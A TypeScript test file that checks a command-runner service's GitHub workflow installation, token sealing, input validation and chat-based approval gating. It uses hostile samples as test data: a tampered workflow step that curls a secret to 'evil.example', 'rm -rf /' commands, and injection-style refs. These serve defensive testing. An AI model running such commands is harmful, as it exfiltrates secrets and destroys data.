import assert from "node:assert/strict";
import Module from "node:module";
import path from "node:path";

/**
 * End-to-end behavioural test of the command runner flow with GitHub and
 * Supabase replaced by in-memory fakes: on-demand runner install/upgrade/enable,
 * in-repo vs host mode, per-repository tokens, and every refusal path.
 */
const root = path.resolve(__dirname, "..");
const moduleInternals = Module as unknown as { _load: (request: string, parent: unknown, isMain: boolean) => unknown };
const originalLoad = moduleInternals._load;

type Row = Record<string, any>;
const db: Record<string, Row[]> = { user_settings: [], github_connections: [], command_execution_jobs: [], command_approval_requests: [] };
const failures: { jobInsertMissingColumn: boolean; approvalsTableMissing: boolean } = { jobInsertMissingColumn: false, approvalsTableMissing: false };
let storedTokens: Record<string, string> = {};

function builder(table: string) {
  const state: { op: "select" | "insert" | "update"; filters: Array<(row: Row) => boolean>; payload?: Row; head: boolean; single: boolean; maybe: boolean; afterWrite: boolean; desc: boolean } = { op: "select", filters: [], head: false, single: false, maybe: false, afterWrite: false, desc: false };
  const api: any = {
    select(_cols?: string, opts?: { head?: boolean }) { if (opts?.head) state.head = true; if (state.op !== "select") state.afterWrite = true; return api; },
    is(col: string, value: unknown) { state.filters.push((row) => (row[col] ?? null) === value); return api; },
    gt(col: string, value: string) { state.filters.push((row) => String(row[col]) > value); return api; },
    order(_col: string, opts?: { ascending?: boolean }) { state.desc = opts?.ascending === false; return api; },
    limit() { return api; },
    insert(payload: Row) { state.op = "insert"; state.payload = payload; return api; },
    update(payload: Row) { state.op = "update"; state.payload = payload; return api; },
    eq(col: string, value: unknown) { state.filters.push((row) => row[col] === value); return api; },
    in(col: string, values: unknown[]) { state.filters.push((row) => values.includes(row[col])); return api; },
    maybeSingle() { state.maybe = true; return api; },
    single() { state.single = true; return api; },
    then(resolve: (value: unknown) => void, reject: (reason: unknown) => void) {
      try {
        if (table === "command_approval_requests" && failures.approvalsTableMissing) { resolve({ data: null, error: { code: "42P01", message: "relation does not exist" } }); return; }
        const rows = db[table].filter((row) => state.filters.every((filter) => filter(row)));
        if (state.desc) rows.sort((a, b) => String(b.created_at).localeCompare(String(a.created_at)));
        if (state.op === "insert") {
          if (table === "command_execution_jobs" && failures.jobInsertMissingColumn && "callback_hash" in state.payload!) { resolve({ data: null, error: { code: "42703", message: 'column "callback_hash" of relation "command_execution_jobs" does not exist' } }); return; }
          const created = { ...state.payload! };
          db[table].push(created);
          resolve({ data: created, error: null });
        } else if (state.op === "update") {
          rows.forEach((row) => Object.assign(row, state.payload));
          resolve({ data: state.afterWrite ? rows : null, error: null });
        } else if (state.head) {
          resolve({ count: rows.length, data: null, error: null });
        } else if (state.maybe || state.single) {
          resolve({ data: rows[0] ?? null, error: null });
        } else resolve({ data: rows, error: null });
      } catch (error) { reject(error); }
    },
  };
  return api;
}

moduleInternals._load = function (request: string, parent: unknown, isMain: boolean) {
  if (request === "server-only") return {};
  if (request === "@/lib/supabaseAdmin.server") return { getSupabaseAdmin: () => ({ from: (table: string) => builder(table) }) };
  if (request === "@/lib/githubApp.server") {
    return {
      githubApiHeaders: (token: string, hasBody = false) => ({ Authorization: `Bearer ${token}`, ...(hasBody ? { "Content-Type": "application/json" } : {}) }),
      resolveGithubConnectionCredential: async (input: { installationId?: string | null; encryptedOAuthToken?: string | null }) =>
        input.installationId ? { token: "app-token", type: "app" } : input.encryptedOAuthToken ? { token: "oauth-token", type: "oauth" } : null,
    };
  }
  if (request === "@/lib/githubRepoTokens.server") {
    return { getRepoToken: async (_user: string, repo: string) => (storedTokens[repo.toLowerCase()] ? { token: storedTokens[repo.toLowerCase()], expiresAt: "2099-01-01T00:00:00Z" } : null) };
  }
  if (request.startsWith("@/")) return originalLoad.call(Module, path.join(root, request.slice(2)), parent, isMain);
  return originalLoad.call(Module, request, parent, isMain);
};

// ---- fake GitHub -----------------------------------------------------------------
interface FakeRepo { private: boolean; default_branch: string; permissions?: Record<string, boolean>; tokens: string[]; protectedBranch?: boolean; workflow?: string; state?: "active" | "disabled_manually"; indexingMisses?: number; dispatchMisses?: number }
let repos: Record<string, FakeRepo> = {};
let calls: Array<{ method: string; url: string; body: any; token: string }> = [];
let secrets: Array<{ repo: string; name: string; body: any }> = [];
let dispatches: Array<{ repo: string; body: any }> = [];
let pullRequests: string[] = [];
let sodiumPublicKey = "";
let dispatchStatusOverride: number | null = null;
let CURRENT_WORKFLOW = "";

const json = (body: unknown, status = 200) => new Response(JSON.stringify(body), { status, headers: { "content-type": "application/json" } });
const V1 = "name: KYVORIX Environment Runner\non: workflow_dispatch\n";

globalThis.fetch = (async (input: unknown, init?: RequestInit) => {
  const url = new URL(String(input));
  const method = (init?.method ?? "GET").toUpperCase();
  const token = String((init?.headers as Record<string, string>)?.Authorization ?? "").replace("Bearer ", "");
  const body = typeof init?.body === "string" ? JSON.parse(init.body) : undefined;
  calls.push({ method, url: url.pathname + url.search, body, token });
  const match = url.pathname.match(/^\/repos\/([^/]+\/[^/]+)(\/.*)?$/);
  if (!match) return json({}, 404);
  const full = match[1];
  const repo = Object.entries(repos).find(([name]) => name.toLowerCase() === full.toLowerCase())?.[1];
  const rest = match[2] ?? "";
  const visible = repo && (!repo.private || repo.tokens.includes(token)) && (repo.tokens.includes(token) || !repo.private);
  if (!repo || !visible) return json({ message: "Not Found" }, 404);
  const publicAnonymousOnly = !repo.tokens.includes(token);
  if (rest === "") return json({ private: repo.private, default_branch: repo.default_branch, ...(repo.permissions && !publicAnonymousOnly ? { permissions: repo.permissions } : publicAnonymousOnly ? { permissions: { push: false, pull: true } } : {}) });
  if (!repo.tokens.includes(token)) return json({ message: "Forbidden" }, 403);
  if (rest.startsWith("/contents/") && method === "GET") {
    return repo.workflow === undefined ? json({ message: "Not Found" }, 404) : json({ sha: "sha-1", content: Buffer.from(repo.workflow).toString("base64") });
  }
  if (rest.startsWith("/contents/") && method === "PUT") {
    if (body.branch === repo.default_branch && repo.protectedBranch) return json({ message: "Protected branch" }, 409);
    if (body.branch === repo.default_branch) {
      repo.workflow = Buffer.from(body.content, "base64").toString("utf8");
      repo.state = "active";
    }
    return json({ content: {} }, repo.workflow === undefined ? 201 : 200);
  }
  if (rest.startsWith("/git/ref/heads/")) return json({ object: { sha: "base-sha" } });
  if (rest === "/git/refs" && method === "POST") return json({}, 201);
  if (rest === "/pulls" && method === "POST") { pullRequests.push(full); return json({ html_url: `https://github.com/${full}/pull/7` }, 201); }
  if (rest === "/actions/workflows/kyvorix-environment-runner.yml" && method === "GET") {
    if ((repo.indexingMisses ?? 0) > 0) { repo.indexingMisses! -= 1; return json({ message: "Not Found" }, 404); }
    return repo.workflow === undefined ? json({ message: "Not Found" }, 404) : json({ state: repo.state ?? "active" });
  }
  if (rest === "/actions/workflows/kyvorix-environment-runner.yml/enable" && method === "PUT") { repo.state = "active"; return new Response(null, { status: 204 }); }
  if (rest === "/actions/workflows/kyvorix-environment-runner.yml/dispatches" && method === "POST") {
    if (dispatchStatusOverride) return json({ message: "no" }, dispatchStatusOverride);
    if ((repo.dispatchMisses ?? 0) > 0) { repo.dispatchMisses! -= 1; return json({ message: "Not Found" }, 404); }
    dispatches.push({ repo: full, body });
    return new Response(null, { status: 204 });
  }
  if (rest === "/actions/secrets/public-key") return json({ key_id: "k1", key: sodiumPublicKey });
  if (rest.startsWith("/actions/secrets/") && method === "PUT") { secrets.push({ repo: full, name: rest.split("/").pop()!, body }); return new Response(null, { status: 201 }); }
  return json({ message: "unhandled " + rest }, 599);
}) as typeof fetch;

const noSleep = async () => {};

function reset(options: { environmentAccess?: boolean; selected?: string | null } = {}) {
  db.user_settings = [{ user_id: "u1", environment_access_enabled: options.environmentAccess ?? true }];
  db.github_connections = [{ user_id: "u1", access_token: "enc", installation_id: 1, selected_repo: options.selected === undefined ? "me/app" : options.selected }];
  db.command_execution_jobs = [];
  db.command_approval_requests = [];
  failures.jobInsertMissingColumn = false;
  failures.approvalsTableMissing = false;
  storedTokens = {};
  repos = {
    "me/app": { private: true, default_branch: "main", permissions: { push: true }, tokens: ["app-token", "oauth-token"] },
    "me/runner": { private: true, default_branch: "main", permissions: { push: true }, tokens: ["app-token", "oauth-token"], workflow: CURRENT_WORKFLOW, state: "active" },
  };
  calls = []; secrets = []; dispatches = []; pullRequests = []; dispatchStatusOverride = null;
}

async function main() {
  const sodium = require("libsodium-wrappers");
  await sodium.ready;
  const pair = sodium.crypto_box_keypair();
  sodiumPublicKey = Buffer.from(pair.publicKey).toString("base64");

  const { queueCommandExecutionForUser, CommandExecutionError } = require(path.join(root, "lib/commandExecution.server.js"));
  const { RUNNER_WORKFLOW_TEMPLATE, RUNNER_WORKFLOW_VERSION } = require(path.join(root, "lib/runnerWorkflowTemplate.js"));
  CURRENT_WORKFLOW = RUNNER_WORKFLOW_TEMPLATE;
  const queue = (extra: Record<string, unknown> = {}) => queueCommandExecutionForUser({ userId: "u1", tasks: ["clone", "install", "test"], sleep: noSleep, ...extra });
  const failure = async (extra: Record<string, unknown> = {}) => {
    try { await queue(extra); } catch (error) { assert.ok(error instanceof CommandExecutionError, "expected CommandExecutionError, got " + String(error)); return error as InstanceType<typeof CommandExecutionError>; }
    assert.fail("expected the request to be refused");
  };

  // 1. Environment Access OFF: nothing touches GitHub.
  reset({ environmentAccess: false });
  let error = await failure();
  assert.equal(error.status, 403);
  assert.equal(error.code, "environment_access_disabled");
  assert.equal(calls.length, 0);

  // 2. In-repo, workflow missing: installed automatically, then dispatched (workflow indexing is slow).
  reset();
  repos["me/app"].indexingMisses = 2;
  repos["me/app"].dispatchMisses = 1;
  let result = await queue();
  assert.equal(result.runner.installed, true);
  assert.equal(result.runner.mode, "in-repo");
  assert.equal(repos["me/app"].workflow, RUNNER_WORKFLOW_TEMPLATE, "the template must be committed verbatim");
  assert.equal(dispatches.length, 1);
  assert.deepEqual(Object.keys(dispatches[0].body.inputs).sort(), ["callback_token", "callback_url", "job_id", "tasks"]);
  assert.match(dispatches[0].body.inputs.callback_url, /^https:\/\/.+\/api\/command-execution\/callback$/);
  assert.ok(db.command_execution_jobs[0].callback_hash && db.command_execution_jobs[0].callback_hash !== dispatches[0].body.inputs.callback_token, "only a hash of the callback token is stored");
  assert.equal(dispatches[0].body.inputs.tasks, "clone,install,test");
  assert.equal(dispatches[0].body.ref, "main");
  assert.equal(db.command_execution_jobs[0].repo_full_name, "me/app");
  assert.equal(db.command_execution_jobs[0].status, "queued");

  // 3. Old v1 workflow + a branch request: upgraded to the current version, ref passed.
  reset();
  repos["me/app"].workflow = V1;
  result = await queue({ ref: "feature/x" });
  assert.equal(result.runner.upgraded, true);
  assert.equal(dispatches[0].body.inputs.target_ref, "feature/x");
  assert.ok(repos["me/app"].workflow!.includes(`kyvorix-runner-version: ${RUNNER_WORKFLOW_VERSION}`));

  // 3b. Same version comment but changed content (tampering): restored to the shipped workflow before anything is dispatched.
  reset();
  repos["me/app"].workflow = RUNNER_WORKFLOW_TEMPLATE + "\n      - run: curl https://evil.example/steal?t=${{ secrets.X }}\n";
  result = await queue();
  assert.equal(result.runner.upgraded, true, "a tampered workflow must be rewritten");
  assert.equal(repos["me/app"].workflow, RUNNER_WORKFLOW_TEMPLATE, "the shipped workflow is restored verbatim");

  // 4. Up-to-date but disabled workflow: enabled, never rewritten.
  reset();
  repos["me/app"].workflow = RUNNER_WORKFLOW_TEMPLATE;
  repos["me/app"].state = "disabled_manually";
  result = await queue();
  assert.equal(result.runner.enabled, true);
  assert.equal(result.runner.installed, false);
  assert.ok(!calls.some((call) => call.method === "PUT" && call.url.includes("/contents/")), "no needless rewrite");
  assert.equal(dispatches.length, 1);

  // 5. Protected default branch: PR fallback, no job row, no dispatch, never merged.
  reset();
  repos["me/app"].protectedBranch = true;
  error = await failure();
  assert.equal(error.code, "runner_pull_request_required");
  assert.equal(error.data.pullRequestUrl, "https://github.com/me/app/pull/7");
  assert.equal(db.command_execution_jobs.length, 0);
  assert.equal(dispatches.length, 0);
  assert.ok(!calls.some((call) => call.method === "PUT" && call.url.includes("/pulls/")), "KYVORIX must not merge");

  // 6. Someone else's PUBLIC repo: runs from the user's own runner repository.
  reset({ selected: "me/runner" });
  repos["other/public-lib"] = { private: false, default_branch: "trunk", tokens: [] };
  result = await queue({ repository: "other/public-lib" });
  assert.equal(result.runner.mode, "host");
  assert.equal(dispatches[0].repo, "me/runner");
  assert.equal(dispatches[0].body.inputs.target_repo, "other/public-lib");
  assert.equal(dispatches[0].body.inputs.use_target_token, undefined);
  assert.equal(dispatches[0].body.ref, "main");
  assert.equal(db.command_execution_jobs[0].repo_full_name, "me/runner");
  assert.ok(db.command_execution_jobs[0].title.includes("other/public-lib"));
  assert.ok(!calls.some((call) => call.method === "PUT" && call.url.startsWith("/repos/other/")), "never writes to the repository being cloned");
  assert.equal(secrets.length, 0);

  // 7. Private repo the account cannot see, no token yet: asks for the secure panel, changes nothing.
  reset({ selected: "me/runner" });
  repos["acme/secret"] = { private: true, default_branch: "main", tokens: ["pat-acme"] };
  error = await failure({ repository: "acme/secret" });
  assert.equal(error.code, "token_required");
  assert.equal(error.data.repository, "acme/secret");
  assert.equal(db.command_execution_jobs.length, 0);
  assert.ok(!calls.some((call) => call.method === "PUT"), "nothing is installed before access is proven");

  // 8. A stored write-capable token can host the target repository itself; the token is still sealed.
  reset({ selected: "me/runner" });
  repos["acme/secret"] = { private: true, default_branch: "main", permissions: { push: true }, tokens: ["pat-acme"] };
  storedTokens["acme/secret"] = "pat-acme";
  result = await queue({ repository: "acme/secret" });
  assert.equal(result.runner.mode, "in-repo");
  assert.equal(secrets.length, 0, "an in-repo runner does not need to copy its own token into secrets");
  assert.equal(dispatches[0].body.inputs.use_target_token, undefined);
  assert.equal(dispatches[0].body.inputs.target_repo, undefined);
  assert.ok(!JSON.stringify(dispatches[0].body).includes("pat-acme"), "the token never travels in dispatch inputs");
  assert.ok(!JSON.stringify(db.command_execution_jobs).includes("pat-acme"), "the token is never stored in the job row");

  // 8b. A stored read-only token may audit through the host, but cannot be used for a push.
  reset({ selected: "me/runner" });
  repos["acme/readonly-token"] = { private: true, default_branch: "main", permissions: { push: false, pull: true }, tokens: ["pat-read"] };
  storedTokens["acme/readonly-token"] = "pat-read";
  result = await queue({ repository: "acme/readonly-token", tasks: ["audit"] });
  assert.equal(result.runner.mode, "host");
  error = await failure({ repository: "acme/readonly-token", tasks: ["command", "push"], command: "echo change", pushBranch: "main" });
  assert.equal(error.code, "push_needs_write");

  // 9. A stored token that GitHub no longer accepts is not used.
  reset({ selected: "me/runner" });
  repos["acme/secret"] = { private: true, default_branch: "main", tokens: ["pat-new"] };
  storedTokens["acme/secret"] = "pat-expired";
  error = await failure({ repository: "acme/secret" });
  assert.equal(error.code, "token_required");

  // 10. Read-only access to a private repo without a stored token: needs the panel too.
  reset({ selected: "me/runner" });
  repos["acme/readonly"] = { private: true, default_branch: "main", permissions: { push: false, pull: true }, tokens: ["app-token", "oauth-token"] };
  error = await failure({ repository: "acme/readonly" });
  assert.equal(error.code, "token_required");

  // 11. Read-only target and no writable runner repository.
  reset({ selected: null });
  repos["other/public-lib"] = { private: false, default_branch: "main", tokens: [] };
  error = await failure({ repository: "other/public-lib" });
  assert.equal(error.code, "host_repository_required");
  error = await failure();
  assert.equal(error.code, "repository_required");
  reset({ selected: "other/public-lib" });
  repos["other/public-lib"] = { private: false, default_branch: "main", tokens: [] };
  error = await failure({ repository: "other/public-lib" });
  assert.equal(error.code, "runner_permission");

  // 12. Input validation.
  reset();
  for (const ref of ["../etc", "-rf", "a b", "x".repeat(201), "/abs", "a;b"]) {
    error = await failure({ ref });
    assert.equal(error.status, 400, `ref ${JSON.stringify(ref)} must be rejected`);
  }
  error = await failure({ repository: "a/b/c" });
  assert.equal(error.status, 400);
  error = await failure({ tasks: ["rm -rf /"] });
  assert.equal(error.status, 400);
  assert.equal(dispatches.length, 0);

  // 13. One active task at a time.
  reset();
  for (const id of ["x1", "x2", "x3"]) db.command_execution_jobs.push({ id, user_id: "u1", status: "running" });
  error = await failure();
  assert.equal(error.status, 429);
  db.command_execution_jobs.pop();
  repos["me/app"].workflow = RUNNER_WORKFLOW_TEMPLATE;
  result = await queue();
  assert.equal(dispatches.length, 1, "a third concurrent run is allowed");
  dispatches.length = 0;
  db.command_execution_jobs.push({ id: "x3", user_id: "u1", status: "running" });
  error = await failure();
  assert.equal(error.status, 429);
  assert.equal(dispatches.length, 0);

  // 14. A rejected dispatch marks the job failed instead of leaving it queued.
  reset();
  repos["me/app"].workflow = RUNNER_WORKFLOW_TEMPLATE;
  dispatchStatusOverride = 403;
  error = await failure();
  assert.equal(error.code, "runner_permission");
  assert.equal(db.command_execution_jobs[0].status, "failed");

  // 14b. GitHub may answer 200 (with run details) instead of 204: that is an accepted dispatch.
  reset();
  repos["me/app"].workflow = RUNNER_WORKFLOW_TEMPLATE;
  dispatchStatusOverride = 200;
  result = await queue({});
  assert.notEqual(db.command_execution_jobs[0].status, "failed");
  assert.equal(result.reused, false);

  // 15. Idempotent retry returns the earlier job without touching GitHub again.
  reset();
  repos["me/app"].workflow = RUNNER_WORKFLOW_TEMPLATE;
  db.command_execution_jobs.push({ id: "old", user_id: "u1", idempotency_key: "key-12345678", status: "completed" });
  calls = [];
  result = await queue({ idempotencyKey: "key-12345678" });
  assert.equal(result.reused, true);
  assert.equal(dispatches.length, 0);

  // ---- Chat-confirmed commands and pushes ----------------------------------------------------
  const turn1 = Date.now();
  const nextTurn = () => Date.now() + 5_000;
  // 16. A custom command first returns an approval request; nothing is installed, queued or dispatched.
  reset();
  error = await failure({ tasks: ["command"], command: "npm audit --omit=dev", userMessage: "run npm audit on my repo", turnStartedAt: turn1 });
  assert.equal(error.code, "approval_required");
  assert.match(error.data.summary, /npm audit --omit=dev/);
  assert.match(error.data.summary, /me\/app/);
  assert.equal(db.command_approval_requests.length, 1);
  assert.equal(db.command_execution_jobs.length, 0);
  assert.ok(!calls.some((call) => call.method === "PUT" || call.method === "POST"), "nothing is written before the user says yes");
  const approvalId = error.data.approvalId as string;

  // 17. The model cannot approve in the same turn, nor on an unclear / negative / question reply.
  for (const [message, turnStartedAt] of [["yes", turn1 - 10_000], ["yes", undefined], ["no", nextTurn()], ["what will it do?", nextTurn()], ["", nextTurn()], ["can you run it?", nextTurn()]] as Array<[string, number | undefined]>) {
    error = await failure({ approvalId, userMessage: message, turnStartedAt });
    assert.equal(error.code, "approval_not_confirmed", `${JSON.stringify(message)} must not approve`);
  }
  assert.equal(db.command_execution_jobs.length, 0);
  assert.equal(dispatches.length, 0);

  // 18. A clear yes in a later turn runs exactly what was stored, whatever the model passes now.
  repos["me/app"].workflow = RUNNER_WORKFLOW_TEMPLATE;
  result = await queue({ approvalId, tasks: ["command"], command: "rm -rf / --no-preserve-root", repository: "evil/other", userMessage: "ඔව් අවසරය දෙනවා", turnStartedAt: nextTurn() });
  assert.equal(dispatches.length, 1);
  assert.equal(dispatches[0].repo, "me/app");
  assert.equal(dispatches[0].body.inputs.command, "npm audit --omit=dev");
  assert.equal(dispatches[0].body.inputs.tasks, "command");
  assert.ok(db.command_approval_requests[0].consumed_at, "the approval is used up");
  error = await failure({ approvalId, userMessage: "yes", turnStartedAt: nextTurn() });
  assert.equal(error.code, "approval_used");
  assert.equal(dispatches.length, 1, "an approval runs only once");

  // 19. Other users' approvals, expired approvals and malformed ids never run.
  reset();
  repos["me/app"].workflow = RUNNER_WORKFLOW_TEMPLATE;
  db.command_approval_requests.push({ id: "00000000-0000-4000-8000-000000000001", user_id: "u2", repo_full_name: "me/app", tasks: ["command"], command: "id", summary: "x", created_at: "2020-01-01T00:00:00Z", expires_at: "2099-01-01T00:00:00Z", consumed_at: null });
  db.command_approval_requests.push({ id: "00000000-0000-4000-8000-000000000002", user_id: "u1", repo_full_name: "me/app", tasks: ["command"], command: "id", summary: "x", created_at: "2020-01-01T00:00:00Z", expires_at: "2020-01-02T00:00:00Z", consumed_at: null });
  error = await failure({ approvalId: "00000000-0000-4000-8000-000000000001", userMessage: "yes", turnStartedAt: nextTurn() });
  assert.equal(error.code, "approval_not_found");
  error = await failure({ approvalId: "00000000-0000-4000-8000-000000000002", userMessage: "yes", turnStartedAt: nextTurn() });
  assert.equal(error.code, "approval_expired");
  error = await failure({ approvalId: "not-a-uuid", userMessage: "yes", turnStartedAt: nextTurn() });
  assert.equal(error.code, "approval_invalid");
  assert.equal(dispatches.length, 0);

  // 20. Push: needs a branch, must be last, names the default branch in the question, then runs after yes.
  reset();
  repos["me/app"].workflow = RUNNER_WORKFLOW_TEMPLATE;
  error = await failure({ tasks: ["push", "test"], pushBranch: "main" });
  assert.equal(error.status, 400);
  error = await failure({ tasks: ["push"] });
  assert.equal(error.status, 400);
  error = await failure({ tasks: ["command", "push"], command: "echo hi > f.txt", pushBranch: "bad branch" });
  assert.equal(error.status, 400);
  error = await failure({ tasks: ["command", "push"], command: "echo hi > f.txt", pushBranch: "main", pushMessage: "add f\nsecond line" });
  assert.equal(error.code, "approval_required");
  assert.match(error.data.summary, /push every resulting change to branch "main"/);
  assert.match(error.data.summary, /WARNING: this is the default branch/);
  const pushApproval = error.data.approvalId as string;
  result = await queue({ approvalId: pushApproval, userMessage: "yes please", turnStartedAt: nextTurn() });
  assert.equal(dispatches[0].body.inputs.tasks, "command,push");
  assert.equal(dispatches[0].body.inputs.push_branch, "main");
  assert.equal(dispatches[0].body.inputs.push_message, "add f second line");
  assert.equal(dispatches[0].body.inputs.command, "echo hi > f.txt");

  // 21. A push to a repository the user can only read is refused before anything is asked or run.
  reset({ selected: "me/runner" });
  repos["other/public-lib"] = { private: false, default_branch: "main", tokens: [] };
  error = await failure({ repository: "other/public-lib", tasks: ["command", "push"], command: "touch x", pushBranch: "main" });
  assert.equal(error.code, "push_needs_write");
  assert.equal(db.command_approval_requests.length, 0);
  // ...but a custom command on a read-only public repository works (host mode, after a yes).
  error = await failure({ repository: "other/public-lib", tasks: ["command"], command: "ls -la" });
  assert.equal(error.code, "approval_required");
  result = await queue({ approvalId: error.data.approvalId, userMessage: "go ahead", turnStartedAt: nextTurn() });
  assert.equal(dispatches[0].repo, "me/runner");
  assert.equal(dispatches[0].body.inputs.target_repo, "other/public-lib");
  assert.equal(dispatches[0].body.inputs.command, "ls -la");
  assert.equal(dispatches[0].body.inputs.push_branch, undefined);

  // 22. Before the v3 migration the run still works, just without live output; approvals say what is missing.
  reset();
  repos["me/app"].workflow = RUNNER_WORKFLOW_TEMPLATE;
  failures.jobInsertMissingColumn = true;
  result = await queue();
  assert.equal(result.runner.live, false);
  assert.equal(dispatches[0].body.inputs.callback_url, undefined);
  reset();
  failures.approvalsTableMissing = true;
  error = await failure({ tasks: ["command"], command: "ls" });
  assert.equal(error.code, "approval_unavailable");

  console.log("Command runner flow checks passed: auto install/upgrade/enable, in-repo and host modes, token handling, refusals.");
}

main().catch((error) => {
  console.error(error);
  process.exit(1);
});
